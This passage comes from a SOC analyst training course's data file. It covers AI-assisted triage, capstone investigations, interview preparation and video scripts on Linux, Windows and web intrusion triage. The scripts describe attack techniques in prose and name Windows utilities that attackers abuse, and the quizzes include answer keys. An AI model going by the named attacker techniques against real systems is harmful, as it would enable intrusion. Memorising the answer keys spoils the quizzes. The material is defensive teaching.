          { p: "A model summarising an alert is useful. A model closing one is not, until someone has measured its error rate on your data and accepts it. The failure modes are predictable, and knowing them is now part of the job." },
          { ul: ["<strong>Confident and wrong</strong>: a fluent explanation for activity it has not actually verified.", "<strong>Stale knowledge</strong>: judging a new tool by what it saw in training, or inventing a verdict for a hash it cannot look up.", "<strong>Prompt injection</strong>: text inside a log line or an email body that tells the model what to conclude.", "<strong>Silent truncation</strong>: the summary omits the one line that mattered because it was at the bottom of a long alert.", "<strong>Automation bias</strong>: the analyst stops checking because the summary is usually right."] },
          { p: "The rule that keeps this safe: the model may draft, and a person signs. Whatever the model says, the evidence in the ticket has to stand on its own, and the decision has to be traceable to something a human looked at." }
        ]),
        L("Build the dashboard", "Practice", 22, [
          { p: "Three panels: alert volume by rule over seven days, top ten hosts by alert count, and false-positive ratio per rule. Then a workbook page and three tickets written to the standard above." },
          { p: "Finally automate one enrichment step with a small script, and test it on one known-bad and one known-good indicator so you can show it does not just say yes." },
          { p: "The dashboard is the artefact a hiring manager will ask about, so make the numbers mean something and be ready to explain what you would delete." }
        ])
      ],
      practical: { slug: "soc-dashboard", title: "A dashboard and three tickets", min: 70, xp: 180, brief: "Build a SOC dashboard: alert volume by rule, top hosts, false-positive ratio. Write a workbook and three tickets, and automate one enrichment step with a small script.", steps: [{ t: "Build three panels", s: "Volume, hosts, FP ratio" }, { t: "Write the workbook", s: "Indicators and known-good" }, { t: "Write three tickets", s: "One per scenario" }, { t: "Automate one step", s: "Any small script" }] },
      test: {
        count: 10, pass: 80,
        questions: [
          { cat: "Tickets", q: "What does a ticket need so the next analyst does not repeat your work?", opts: ["The tool you used", "The checks you ran with their results and the reason for your decision", "A severity score", "The user's phone number"], a: 1, why: "Evidence and reasoning are what make a ticket reusable. The rest is context." },
          { cat: "Tickets", q: "You closed an alert as benign but did not record why. What is the real cost?", opts: ["None, it is closed", "The next analyst redoes the work and trusts your closures less", "A slower SLA", "The ticket reopens automatically"], a: 1, why: "An unexplained closure destroys the audit trail and the team's trust in closed tickets." },
          { cat: "Handover", q: "What belongs in a handover note?", opts: ["Only the confirmed facts", "What you believe, what you are unsure about, what you changed, and what you need", "The full raw log export", "A recommendation to close"], a: 1, why: "Uncertainty is part of the handover. Hiding it produces confident wrong conclusions downstream." },
          { cat: "Handover", q: "You isolated a host and are escalating. Which fact matters most to the next person?", opts: ["The hostname", "That the host is isolated and nothing else has been changed", "The time you started", "Which tool you used"], a: 1, why: "They must know the current state of the environment before they touch anything." },
          { cat: "Workbook", q: "Why does an undated known-good list become dangerous?", opts: ["It gets too long", "An old exception can now be the thing hiding in plain sight", "It slows the SIEM", "Analysts stop reading it"], a: 1, why: "Exceptions age badly. Without dates and review, they become blind spots." },
          { cat: "Metrics", q: "Which metric actually tells you the SOC is improving?", opts: ["Alerts per day", "False-positive ratio per rule", "Tickets closed per analyst", "Average handle time"], a: 1, why: "Per-rule ratios show which detections are working and which are training analysts to ignore them." },
          { cat: "Metrics", q: "Why is 'average handle time' harmful as a standalone target?", opts: ["It is hard to measure", "It rewards closing fast, which gets gamed", "It ignores weekends", "It needs a SIEM licence"], a: 1, why: "Any metric that rewards speed alone will be met by going faster, not by working better." },
          { cat: "Automation", q: "Which part of a phishing playbook is safest to automate?", opts: ["The final verdict", "The enrichment lookups and ticket updates", "The user notification wording", "The severity decision"], a: 1, why: "Lookups are mechanical and repeatable. The judgement about intent is where automation goes wrong quietly." },
          { cat: "Automation", q: "What must every playbook have before you trust it?", opts: ["A known-bad sample it escalates and a known-good sample it does not", "A named owner", "An API key", "A weekly review"], a: 0, why: "Both directions must be tested, or you only know it says yes." },
          { cat: "AI", q: "What is the safe division of labour with a model doing triage?", opts: ["The model decides and the analyst audits", "The model drafts and a person signs, with evidence in the ticket", "The model only formats text", "The model handles low-severity alerts alone"], a: 1, why: "Drafting is where models help. Signing is where accountability lives, and it must trace to something a human checked." }
        ]
      }
    },

    {
      num: 20, id: "m20", slug: "capstone-a", phase: 5, hours: 10,
      title: "Capstone A: dataset investigation",
      blurb: "A full intrusion on Splunk BOTS v3. Timeline, indicators, root cause, containment.",
      guide: "No hints on this one. You have the method now.",
      lessons: [
        L("The brief and the dataset", "Reading", 10, [
          { p: "BOTS v3 is a real intrusion, captured in Splunk's Boss of the SOC competition and published as a pre-indexed app. It is messy in the way real data is messy: multiple hosts, several accounts, some of the activity legitimate and some not, and no pointer telling you which is which." },
          { p: "Install it as a Splunk app, then confirm the indexes are populated before you start. A hunt on empty indexes produces confident nonsense." },
          { code: "# confirm the data is there\n| metadata type=sourcetypes index=botsv3\n| sort - totalCount\n\n| tstats count where index=botsv3 by host\n| sort - count" },
          { p: "The brief: find the intrusion, establish how it started, what it did, which accounts and hosts it touched, and recommend containment. Nobody will tell you whether you got it right until you submit the report, which is exactly how the job works." },
          { callout: { eyebrow: "Method over memory", p: "You are not expected to know the answer. You are expected to show the path: hypothesis, query, evidence, conclusion, next query." } }
        ]),
        L("Working the investigation", "Practice", 60, [
          { p: "Start wide and narrow with evidence. The order that works: what hosts exist, what sourcetypes cover them, which accounts authenticate where, then which of those events are rare." },
          { code: "# who logged in, from where, and how often\nindex=botsv3 sourcetype=WinEventLog:Security EventCode=4624\n| stats count values(Logon_Type) as types by src_ip, dest, Account_Name\n| sort - count\n\n# what is rare on this estate\nindex=botsv3 earliest=0\n| stats count by sourcetype, host\n| eventstats avg(count) as avg stdev(count) as sd\n| eval z = (count - avg) / sd\n| where abs(z) > 2" },
          { p: "Keep a running timeline as you go, in a file, with timestamps and the query that produced each row. Reconstruction at the end from memory always loses the thread, and the timeline is the deliverable." },
          { p: "When you find one host, pivot rather than celebrate: same account elsewhere, same binary elsewhere, same destination IP from anywhere. One compromised host is a symptom; the question is how many." }
        ]),
        L("Writing the report", "Practice", 30, [
          { p: "Six sections, in this order: executive summary in plain language, timeline, affected assets and accounts, root cause, indicators, containment and remediation. Anything that cannot be traced to a query does not belong in it." },
          { ul: ["<strong>Executive summary</strong>: four sentences a non-technical manager can repeat.", "<strong>Timeline</strong>: UTC, one row per event, with the source of each.", "<strong>Root cause</strong>: the earliest event you can defend, and your confidence in it.", "<strong>Indicators</strong>: only ones you would actually block, with a note on whether they are still live.", "<strong>Containment</strong>: what to isolate, disable, reset, and in what order.", "<strong>Gaps</strong>: what you could not determine and which log source would have told you."] },
          { p: "The gaps section is graded. An investigation that claims completeness on a dataset with missing telemetry is a report that has not understood its own evidence." }
        ])
      ],
      practical: { slug: "bots-v3", title: "BOTS v3 investigation", min: 300, xp: 400, brief: "A full intrusion on a real dataset: Splunk BOTS v3, pre-indexed, 320 MB, no licence limits. Deliver an investigation report with timeline, indicators, root cause and a containment recommendation. Graded against a rubric.", steps: [{ t: "Install the dataset", s: "Pre-indexed app" }, { t: "Scope the intrusion", s: "Hosts and accounts" }, { t: "Build the timeline", s: "Ordered, defended" }, { t: "Write the report", s: "Rubric graded" }] },
      test: { count: 0, pass: 80, questions: [] }
    },

    {
      num: 21, id: "m21", slug: "capstone-b", phase: 5, hours: 10,
      title: "Capstone B: live-fire",
      blurb: "A staged intrusion replays into your SIEM for three hours. Detect, triage, respond, then write the detection you were missing.",
      guide: "Three hours on the clock, staged logs already flowing. Snapshot first, then go.",
      lessons: [
        L("The scenario", "Reading", 10, [
          { p: "You are the analyst on shift. A Linux web server and a Windows workstation sit in your lab, Wazuh and Splunk are watching both, and the intrusion has already happened. The staged bundle that ships with this module replays it into your SIEM: real-looking events, in the order they occurred, starting the moment you begin." },
          { p: "Before the clock starts: snapshot both VMs, confirm the agents are reporting, and confirm your alerts fire on the sample event included in the bundle. An exercise where the detection pipeline was broken the whole time teaches you nothing." },
          { code: "# confirm the pipeline before you start\n# on the Wazuh manager\ntail -f /var/ossec/logs/alerts/alerts.log\n\n# on the agent\nsudo systemctl status wazuh-agent\n\n# prove an alert arrives: replay the sample event shipped with the bundle\nsudo cat samples/alert-check.json >> /var/log/auth.log" },
          { p: "Rules: no hints during the three hours, notes in one file with timestamps, and every action you take recorded as if a colleague will review it. Because they will." }
        ]),
        L("Three hours on the clock", "Practice", 180, [
          { p: "The bundle runs on a timer. Events land in the order the intrusion happened, at the pace of a real shift, and you do not know what comes next. Work the queue as it fills, oldest first inside SLA, and keep a running timeline in one file with timestamps." },
          { code: "# what you will be reading, per host\nindex=wazuh\n| stats count by rule.description, agent.name\n| sort - count\n\nindex=linux_secure \"Accepted password\"\n| stats count by src_ip, user\n| sort - count\n\nindex=wineventlog EventCode=4688\n| stats values(CommandLine) as cmd by ParentProcessName" },
          { p: "Time yourself per alert. For each one: which rule fired, what the evidence says, and whether the ticket you would write is accurate. Speed under load is the thing being trained, and the timeline is the artefact." },
          { p: "At least one behaviour in the bundle has no rule that catches it. Finding that gap is the point: you cannot write a detection for something you never noticed." },
          { callout: { eyebrow: "If it breaks", p: "A dead agent or a full disk is part of the exercise. Diagnose it the way you would on shift, and note the time you lost." } }
        ]),
        L("The report and the detection", "Practice", 30, [
          { p: "Two deliverables. An incident report covering what happened, in what order, what you detected and what you missed. And one new detection rule, written from the behaviour the bundle contained but no rule caught, tested against the same staged data." },
          { code: "# the rule has to be provable\n# before: the behaviour produced zero alerts\n# after:  the rule fires on the staged data and stays quiet on a normal day\n\nindex=wazuh \"crontab\"\n| stats count by agent.name, data.srcuser\n| where count > 0" },
          { p: "Restore both snapshots when you are done. A lab you cannot reset is a lab you stop using." }
        ])
      ],
      practical: { slug: "live-fire", title: "Three hours on the clock", min: 210, xp: 400, brief: "A staged intrusion replays into Wazuh and Splunk over three hours. Detect it, triage it, respond - isolate, block, document - and write the detection that was missing. Timed so it feels like a shift rather than an exercise.", steps: [{ t: "Snapshot", s: "Both VMs" }, { t: "Start the replay", s: "Staged bundle" }, { t: "Detect and triage", s: "Under time pressure" }, { t: "Respond and report", s: "Isolate, block, write up" }] },
      test: { count: 0, pass: 80, questions: [] }
    },

    {
      num: 22, id: "m22", slug: "interview-ready", phase: 5, hours: 8,
      title: "Interview and portfolio readiness",
      blurb: "The questions an L1 interview actually asks, and the portfolio that answers them before you speak.",
      guide: "Six write-ups from M10 to M21 and you walk in with proof, not adjectives.",
      lessons: [
        L("The questions an L1 interview asks", "Reading", 12, [
          { p: "The interview is not a trivia test. It is a check on whether you can be trusted with a queue at 3am. Almost every question is one of five, wearing different clothes." },
          { ul: ["<strong>Can you read a log?</strong> 'Here is a firewall line, what happened?' They want the fields named and the meaning stated, not a story.", "<strong>Do you have a method?</strong> 'An alert says a host is beaconing. Walk me through it.' They want order, not speed.", "<strong>Do you know what you do not know?</strong> 'You cannot tell if this is malicious. What now?' Escalation with evidence is the right answer.", "<strong>Can you write?</strong> A ticket or a report sample usually decides it.", "<strong>Will you be a problem on shift?</strong> Handover, escalation, honesty about a miss."] },
          { p: "Prepare six stories: a phishing triage, a false positive you closed properly, a detection you wrote, a hunt that found nothing, an escalation you got right, and a mistake you caught. Each one told in under two minutes, each ending in what you learned." }
        ]),
        L("Answering a triage scenario with a method", "Reading", 11, [
          { p: "When they give you a scenario, say the method out loud. It is the single strongest thing you can do in an L1 interview, because it shows the queue would be safe in your hands." },
          { code: "# say it in this order, every time\n1. what the alert says, in one sentence\n2. what I would confirm first, and in which tool\n3. what would make it benign, and what would make it worse\n4. what I would do with each outcome\n5. who I would tell, and when" },
          { p: "Then stop talking. The most common interview mistake is filling silence with speculation about the attacker. Say what you would check, say what you would not guess, and wait for the next question." },
          { callout: { eyebrow: "The line that lands", p: "I would not know until I looked at the process tree, and if it is not there I would say so in the ticket. It is honest, it is specific, and it is what the job sounds like." } }
        ]),
        L("The certification map", "Reading", 10, [
          { p: "Certifications open doors and do not make you an analyst. The order that pays off fastest for an L1 role, with what each one actually buys you." },
          { ul: ["<strong>CompTIA Security+</strong>: the HR filter in most Gulf and enterprise postings. Broad, cheap, no lab work. Worth having first.", "<strong>Blue Team Level 1 (BTL1)</strong>: practical, hands-on, a lab-based exam that mirrors the job. The strongest single signal for an L1 hire.", "<strong>TryHackMe SAL1</strong>: newer, practical, cheaper, similar signal to BTL1.", "<strong>CompTIA CySA+</strong>: analyst-flavoured, more theory, useful once you are in.", "<strong>GIAC GSEC / GCIH</strong>: excellent and expensive. Usually employer-funded, later.", "<strong>Microsoft SC-200</strong>: worth it if the employer runs Sentinel."] },
          { p: "One practical certification beats three theory ones. If you can only afford one, buy the one with a lab exam, and put the practicals from this course next to it on the CV." }
        ]),
        L("CV and LinkedIn from your own practicals", "Reading", 10, [
          { p: "A junior CV has no job to describe, so the practicals are the experience section. Write them as work, with the outcome, not as coursework." },
          { code: "# weak\nCompleted SOC analyst course. Learned Splunk, Wazuh, MITRE ATT&CK.\n\n# strong\nBuilt a home SOC: Splunk and Wazuh on three VMs, Sysmon and auditd shipped\nin, 14 custom detections mapped to ATT&CK. Investigated a full intrusion on\nSplunk BOTS v3 and produced a timeline, root cause and containment plan.\nRan a three-hour timed incident exercise on a staged intrusion and wrote the\ndetection for the one behaviour my rules missed." },
          { p: "Same facts, different claim. The second one says you have done the work and can describe it. Link the portfolio page at the top; recruiters click it more often than they read the second page." },
          { p: "On LinkedIn, put the tools you have actually used in the headline, not 'aspiring SOC analyst'. Aspiring is what everyone writes; 'Splunk, Wazuh, Sysmon, ATT&CK, home lab' is what gets past a keyword search." }
        ]),
        L("Gulf market reality", "Reading", 10, [
          { p: "The market you are hiring into has specific shapes worth knowing before you apply, because they change what to lead with." },
          { ul: ["<strong>MSSPs hire juniors</strong>: managed security providers in Dubai, Riyadh and Doha run 24/7 shifts and hire in batches. It is the standard entry point and the fastest learning curve.", "<strong>Shift work is normal</strong>: nights and weekends are part of the job. Say yes to it in the interview and you move up the list.", "<strong>Arabic helps</strong>: not required for the technical work, but it matters for report writing and for client-facing roles.", "<strong>Certification-driven HR</strong>: many postings list Security+ as a hard requirement. Get it even if you think it is easy.", "<strong>Banking and energy pay best</strong>: they also interview hardest on process and documentation, which is why the writing modules matter."] },
          { p: "Apply to MSSPs first even if the salary is lower. Eighteen months of real queue time is worth more than a year of waiting for a bank to hire a junior with no production experience." }
        ]),
        L("Build the portfolio page", "Practice", 25, [
          { p: "One page, public, six write-ups from Modules 10 to 21: a phishing triage, a network alert, a Windows investigation, a detection you wrote, the BOTS v3 investigation, and the live-fire report." },
          { p: "Each write-up: the alert, what you checked, what you found, what you decided, what you would do differently. Sanitise anything from a real employer, and never publish data you do not own." },
          { p: "Put the page in the CV header and in your LinkedIn featured section. It is the difference between claiming the skill and showing it." }
        ]),
        L("The mock interview", "Practice", 60, [
          { p: "Sixty minutes, scenario-based, run as a real interview: five scenarios, no preparation between them, and a written ticket after each. I grade against the same rubric a hiring manager uses." },
          { p: "The rubric: method stated, correct first check, honest about uncertainty, escalation appropriate, ticket readable. Four out of five is a hire at L1. Two or fewer means go back to the module that covers the gap." },
          { p: "Record yourself if you can. The gap between what you know and what you say out loud is the thing interviews expose, and it closes only by practising out loud." }
        ])
      ],
      practical: { slug: "portfolio", title: "Portfolio and mock interview", min: 90, xp: 240, brief: "A portfolio page with six write-ups from M10 to M21, then a 60-minute scenario-based mock interview that I run and grade.", steps: [{ t: "Pick six write-ups", s: "M10 to M21" }, { t: "Build the page", s: "Public, linked" }, { t: "Sit the mock", s: "60 minutes, graded" }, { t: "Fix the gaps", s: "From the feedback" }] },
      test: {
        count: 10, pass: 80,
        questions: [
          { cat: "Interview", q: "What are L1 interview questions really testing?", opts: ["Memorised tool commands", "Whether you can be trusted with a live queue", "Certification count", "Speed of typing"], a: 1, why: "Everything asked is a proxy for: would this person be safe on shift at 3am." },
          { cat: "Interview", q: "You are given a scenario and do not know the answer. What is the best move?", opts: ["Guess confidently", "State your method, say what you would check first, and say what you would not guess", "Change the subject", "Ask for a hint"], a: 1, why: "A stated method and honest uncertainty is exactly what the job sounds like." },
          { cat: "Interview", q: "How long should a prepared story run?", opts: ["Under two minutes, ending in what you learned", "As long as needed to be complete", "Thirty seconds", "Five minutes with full detail"], a: 0, why: "Two minutes keeps attention and leaves room for the follow-up question, which is where you win." },
          { cat: "Certifications", q: "Which certification is the strongest single signal for an L1 hire?", opts: ["Security+", "A practical lab-exam certification such as BTL1", "ITIL Foundation", "CCNA"], a: 1, why: "A hands-on exam proves you can do the work. Security+ mostly clears an HR filter." },
          { cat: "Certifications", q: "Why get Security+ even if you think it is easy?", opts: ["It teaches the most", "Many postings list it as a hard requirement", "It is the cheapest", "It never expires"], a: 1, why: "It is a filter, not an education. Filters are cheap to pass and expensive to skip." },
          { cat: "CV", q: "How should practicals appear on a junior CV?", opts: ["As a course list", "As work: what you built, what it produced, what you investigated", "Under hobbies", "Only if asked"], a: 1, why: "With no job to describe, the practicals are the experience section and should read like experience." },
          { cat: "CV", q: "What belongs in a LinkedIn headline instead of 'aspiring SOC analyst'?", opts: ["Your degree", "The tools you have actually used", "Your location", "Your availability"], a: 1, why: "Recruiters search by tool name. 'Aspiring' matches nothing anyone searches for." },
          { cat: "Market", q: "What is the standard entry point in the Gulf market?", opts: ["Banking SOC directly", "An MSSP running 24/7 shifts", "Government CERT", "Freelance consulting"], a: 1, why: "MSSPs hire juniors in batches, and shift experience is the fastest learning curve." },
          { cat: "Portfolio", q: "What makes a portfolio write-up credible?", opts: ["Length", "The alert, what you checked, what you found, what you decided, what you would change", "Screenshots of tools", "A list of certifications"], a: 1, why: "The decision and the reasoning are the evidence. Screenshots prove you opened a tool, not that you can triage." },
          { cat: "Readiness", q: "In the mock interview rubric, which combination means hire at L1?", opts: ["Four of five: method, first check, honesty, escalation, ticket", "Perfect recall of ATT&CK technique numbers", "Five years of experience", "Two of five, done fast"], a: 0, why: "The five behaviours map directly onto what a shift needs from a junior." }
        ]
      }
    }
  ],

  videos: [
    {"id":"v24","n":24,"title":"Incident response process and evidence","module":16,"min":3,"file":"soc-arena-m16.mp4","chapters":[["00:03","Not a mystery"],["00:16","Four phases"],["00:30","In that order"],["00:44","The phase people skip"],["00:55","Severity"],["01:10","Escalation"],["01:20","Order of volatility"],["01:34","Do not reboot"],["01:47","Two records"],["02:00","Saw vs concluded"],["02:11","The edges of authority"],["02:28","The report"]],"note":"Module 16 video","script":[["00:03","An incident is not a mystery to solve. It is a sequence of decisions, made while the clock runs and the information is still incomplete."],["00:16","The process has four phases, and you have already lived two of them. Preparation is the lab and the playbooks. Detection is everything you have done since module one."],["00:30","Then containment, eradication, recovery, in that order. Stop the spread, remove the cause, restore service. Out of order, you spread the damage."],["00:44","The last phase is the one people skip. Write down what happened, and what would have caught it sooner. That page is what stops the next one."],["00:55","Severity decides who gets woken up. Impact times confidence. A domain controller compromised is critical. A failed phish with no click is low."],["01:10","Escalating is not failing. A calm handover with the facts in order is a skill, and it is judged as one."],["01:20","Evidence disappears in a predictable order, so you collect in that order. Memory first, then network state, then running processes, then the disk."],["01:34","Which is why the first thing you do is not reboot. A reboot wipes memory and half your evidence, and it feels like fixing the machine."],["01:47","A hash proves the file you have is the file you collected. A custody sheet proves nobody touched it in between. Both are cheap now and impossible later."],["02:00","Know the difference between what you saw and what you concluded. The log says the document opened. It does not say the user read it."],["02:11","Your authority has edges. You may triage, gather evidence read only, isolate under the playbook, and escalate. You may not delete, reimage, or contact the attacker."],["02:28","So the report is the work. Two pages: summary, timeline, evidence, cause, containment, lessons. Every claim traceable to a line in a log."]]},
    { id: "v23", n: 23, title: "Reading a sandbox report", module: 15, min: 4, file: "soc-arena-m15.mp4",
      chapters: [["00:00", "Title"], ["00:03", "Four answers"], ["00:17", "Not your job"], ["00:33", "A hash"], ["00:49", "One byte"], ["01:04", "Two ways to look"], ["01:29", "The limit"], ["01:41", "Five parts"], ["01:58", "A document"], ["02:23", "A password on the attachment"], ["02:40", "Packed and obfuscated"], ["03:09", "One decision"], ["03:22", "Write the reasoning"]],
      note: "Four answers, hashes, static and dynamic, five parts of a report, documents, packing, and the containment decision.",
      script: [["00:03", "You are not reverse engineering the sample. You need four answers. What did it do, what did it touch, where did it connect, and does this host need isolating now."], ["00:17", "Everything else, the family name and the group behind it, is someone else's job, and at this level mostly guesswork. Saying I do not know the family, here is what it did, is a professional answer."], ["00:33", "A hash proves identity, not intent. The same hash means the same bytes and nothing more. A match against a known-bad list is evidence. No match is not evidence of safety."], ["00:49", "And a hash is easy to change. One byte and it is a different file. That is why blocklists age badly, and why the behaviour in the report matters more than the fingerprint."], ["01:04", "There are two ways to look at a file. Static looks without running it: readable text, the libraries it imports, its structure. Dynamic runs it in a sandbox, which is an isolated machine built for exactly this, and records what happens. For your work, read the dynamic report, because it shows behaviour."], ["01:29", "The limitation is that a sample can tell it is in a sandbox and behave differently. A report that shows nothing is not proof of innocence."], ["01:41", "In a long report five parts matter and the rest is noise: the process tree, the network connections, the files dropped, the registry changes, and the rule hits. Read them in that order."], ["01:58", "A document that runs code is the most common way in among the alerts you will see. The report shows the word processor starting a shell, and the document is only the delivery. Record the document hash, the macro's first action, usually a download, the address it fetched, and what ran next."], ["02:23", "One more signal worth knowing: a password on the attachment. A password-protected archive defeats scanning, so if the email body contains the password, the attachment is suspicious by design."], ["02:40", "Packed malware is compressed or encrypted with a small stub that unpacks it when it runs. The signs are few imports, high entropy, which is a measure of how random the bytes look, and few readable strings. Obfuscation is the script version: base64, concatenated strings, character codes. Neither is proof on its own, because installers pack too."], ["03:09", "All of it supports one decision: does this host get isolated. The criteria are simple, and you should be able to say them out loud before you act."], ["03:22", "And whatever you choose, write the reasoning. Isolated because the sample contacted a first-seen host every sixty seconds is a decision someone can review. Isolated on its own is not."]] },

    { id: "v22", n: 22, title: "Linux intrusion triage", module: 14, min: 4, file: "soc-arena-m14.mp4",
      chapters: [["00:00", "Title"], ["00:03", "Three lines"], ["00:25", "Three questions"], ["00:47", "Root access"], ["01:09", "Two things at once"], ["01:25", "Four places"], ["01:52", "The direction flips"], ["02:13", "Detect on the parent"], ["02:28", "A web shell"], ["02:54", "Two more"], ["03:25", "Containers"], ["03:47", "Three logs"], ["04:03", "The order"]],
      note: "Login log to persistence: sudo abuse, reverse shells, web shells, miners, tampering, containers. Blind pass first.",
      script: [["00:03", "On Linux the investigation usually starts with three lines in the login log: a run of failures, then a success, then what that session did next. The verdict depends on one question. Was that success a real user, logging in at a time they would normally log in?"], ["00:25", "Three things settle it. Was the account one that should never log in at all, like a service account. Had that address ever appeared in the log before. And how long passed between the successful login and the first command. Seconds means the password was already known, not guessed."], ["00:47", "Root access is where privilege escalation shows up. Three shapes to look for: a normal user opening a root shell, a new entry in the sudoers file, which is the list of who may run what as root, and a command that should never need root asking for it."], ["01:09", "That sudoers edit is two things at once. It is an escalation now, and it is persistence later, because it grants access again even after the password is reset. Treat it as both."], ["01:25", "Linux has four common places to survive a reboot: scheduled jobs in cron, service units in systemd, the shell's own startup files, and the file of authorized SSH keys. Three of them are visible to whoever reads the file. The key is the quiet one, because it grants access with no password at all."], ["01:52", "A reverse shell flips the direction. Instead of the attacker connecting in, the victim connects out, which walks straight through the inbound firewall. The signature is a process making an outbound connection to a high port on an address the host has never talked to."], ["02:13", "Detect it on the parent, not the connection. A web server user starting a shell is the alert. The connection itself may be encrypted, or over in two seconds."], ["02:28", "A web shell is a small file dropped into a web directory that runs commands when someone requests it. The file is the persistence and the web server is the way in, so the access log holds both. On the host, look for files modified recently in the web root, and for the web user owning files it did not create."], ["02:54", "Two more behaviours are worth recognising on sight. A miner shows as sustained processor use, an outbound connection to a mining pool, and a process name that copies a system service. Log tampering is the more serious one: a truncated login log, a stopped logging service, an audit daemon switched off, a cleared history. Any of those on a host you are investigating turns a suspicion into a finding."], ["03:25", "Containers add a layer, and the layer matters because the host kernel is shared, so an escape from a container is a compromise of the host. Three questions for triage: was the container privileged, was it running as root, and did it mount the host filesystem."], ["03:47", "When you triage one, the logs you want are the container runtime's, the application's inside the container, and the host's audit log, which records the container starting and commands being executed inside it."], ["04:03", "And the last thing about this module is the order you work in. You get a bundle of logs with no context and reconstruct the intrusion blind first, because that is what a real ticket looks like. Then you check it against the full dataset with the alerts your own rules produced, which shows you which rules fired, and which ones should have."]] },

    { id: "v21", n: 21, title: "Windows intrusion triage", module: 13, min: 5, file: "soc-arena-m13.mp4",
      chapters: [["00:00", "Title"], ["00:03", "Four ways in"], ["00:29", "Three events"], ["00:51", "Tools already there"], ["01:17", "Encoded"], ["01:37", "Context, not the command"], ["01:58", "Run it again later"], ["02:21", "Where the binary lives"], ["02:34", "Gaining privilege"], ["02:54", "One event"], ["03:08", "Credentials"], ["03:30", "Host to host"], ["04:02", "Leaving"]],
      note: "Four ways in, then execution, LOLBins, persistence, privilege, credentials, lateral movement and exfiltration as one timeline.",
      script: [["00:03", "An intrusion on a Windows estate usually starts one of four ways. A phishing email that led to a document macro. A vulnerable service open to the internet. Stolen credentials used over a remote desktop connection. Or an installer that came from a supplier. Each one leaves a different first footprint."], ["00:29", "Execution is where the telemetry is richest, and one tool records most of it. The process started, with the exact command line. The network connection that followed it. The file it dropped. Three events, and they are the first chapter of the story."], ["00:51", "Attackers prefer the tools already on the machine. Windows ships signed utilities that download files, run scripts and register components, and using those instead of their own malware means there is nothing to detect by hash. Certutil, bitsadmin, mshta, rundll32 and wmic are the usual ones."], ["01:17", "Encoded PowerShell is just base64 of normal text. Decode it before you judge it, because encoded is not proof on its own, since some legitimate installers do it too. A decoded payload that downloads something and runs it is unambiguous."], ["01:37", "The detection that holds up is context, not the command. An unusual parent process for a shell. A hidden window flag. An encoded command longer than a screen. A network connection from that same process within seconds of it starting."], ["01:58", "Windows has four common places to make something run again later, at every logon or on a schedule. The registry run keys, services, scheduled tasks, and the management instrumentation. Each writes its own event, so persistence is one of the easier stages to catch."], ["02:21", "And look at where the binary lives. A service running from the system directory is normal. The same service running from a user-writable folder is a finding."], ["02:34", "An attacker with a normal user account wants more. The signals are a process running as the system account that should not be, a new member added to the local administrators group, and tools that manipulate access tokens."], ["02:54", "The question that always works: did an account gain a privilege it did not have yesterday? That is one event, with a timestamp, and it is a finding you can defend."], ["03:08", "Credentials are the goal, because they let the attacker move without malware. There are two targets. The memory of the process that holds live logons, and the local account database file. Any process that is not a known security product reading that memory is worth an alert."], ["03:30", "Moving host to host uses what the estate already trusts: file sharing, remote management, remote desktop, and scheduled tasks on another machine. Each hop leaves a logon on the destination and a process on the source. So ask which host this account touched next, and whether that host ever talked to it before. Lateral movement is almost always a first-time connection, which is exactly what makes it visible."], ["04:02", "And the last stage has the least malware. Data leaves over encrypted web traffic, a cloud storage API, or DNS. So the signal is volume and destination rather than content. State both in the ticket, and say what you cannot see. Four hundred megabytes to a first-seen address in forty minutes is defensible. Customer data was stolen is not, unless you have the content."]] },

    { id: "v20", n: 20, title: "Web attack detection", module: 12, min: 4, file: "soc-arena-m12.mp4",
      chapters: [["00:00", "Title"], ["00:03", "One line per request"], ["00:22", "Four fields"], ["00:41", "Inside the request"], ["01:01", "Decode it"], ["01:14", "What success looks like"], ["01:31", "File inclusion"], ["01:50", "In the log"], ["02:08", "The scan"], ["02:32", "Correlate by time"], ["02:52", "A webshell"], ["03:13", "A web firewall alert"], ["03:34", "A baseline"]],
      note: "One line per request. SQLi, XSS, traversal, scanner noise, a webshell, and a baseline to compare against.",
      script: [["00:03", "Every web server writes one line per request, and that line is a sentence: who asked, what they asked for, from where, and how it went. Learn the field order once and it applies everywhere with small variations."], ["00:22", "Four fields do most of the work. The request path is what they asked for. The status code is whether it worked. The size is whether they got data back. And the user agent is the program that asked, and the common attack tools name themselves there."], ["00:41", "Attacks arrive inside the request. SQL injection puts quotes, unions and comment markers into a parameter. Cross-site scripting puts script tags or event handlers into anything the site reflects back to a browser."], ["01:01", "Read the raw request, then decode it. Most of what looks like gibberish is URL encoding, and the actual payload is obvious once it is decoded."], ["01:14", "A successful injection usually shows as a normal success with an unusually large response, or as a burst of requests to the same parameter with different payloads. The attacker is probing for the one that works."], ["01:31", "Local file inclusion asks the application to read a file it should not, like the password file on the server. Remote file inclusion goes further and asks it to fetch a file from the attacker's server, which turns into code execution."], ["01:50", "In logs the signal is dot-dot-slash sequences and absolute paths inside a parameter, plus a success with a size that suggests a file came back. Encoded traversal is the same thing with the filter defeated."], ["02:08", "Before the attack comes the scan. A scanner walks a list of paths and records the status of each: success means it exists, forbidden means it exists but is protected, not found means nothing there. Many paths, one host, a few seconds."], ["02:32", "Scanner noise is mostly not an incident on its own. It becomes one when the scan is followed by requests that use what it found. Correlate by time: a scan at ten past ten and a run of requests at twenty past is a story. The scan alone is not."], ["02:52", "A webshell is a small file uploaded through a legitimate feature that then runs commands. The upload is often an ordinary request to an ordinary endpoint, so the access is what gives it away. Search for the path from the upload, not for the word webshell."], ["03:13", "A web firewall alert is a rule that fired before the request reached the application. Useful, and misleading. If it blocked the request and the application never saw it, the severity is low. If it logged it and the request still succeeded, it did not stop it."], ["03:34", "And you cannot spot an attack without a baseline: requests per minute per host, the top twenty paths, and the spread of user agents. Once you have those, the anomalies jump out. A path never requested before, a user agent that is not a browser, a host that triples its rate at three in the morning."]] },

    { id: "v19", n: 19, title: "Network traffic and IDS analysis", module: 11, min: 4, file: "soc-arena-m11.mp4",
      chapters: [["00:00", "Title"], ["00:03", "The workflow"], ["00:22", "Two filters"], ["00:43", "Protocol hierarchy"], ["01:02", "Expert information"], ["01:21", "Where to look next"], ["01:31", "A beacon"], ["01:50", "Jitter"], ["02:07", "DNS tunnelling"], ["02:26", "The answers too"], ["02:41", "Data leaving"], ["03:02", "An IDS rule"], ["03:28", "Four captures"]],
      note: "Summary, host, session, content. Then beacons, DNS tunnelling and one IDS rule.",
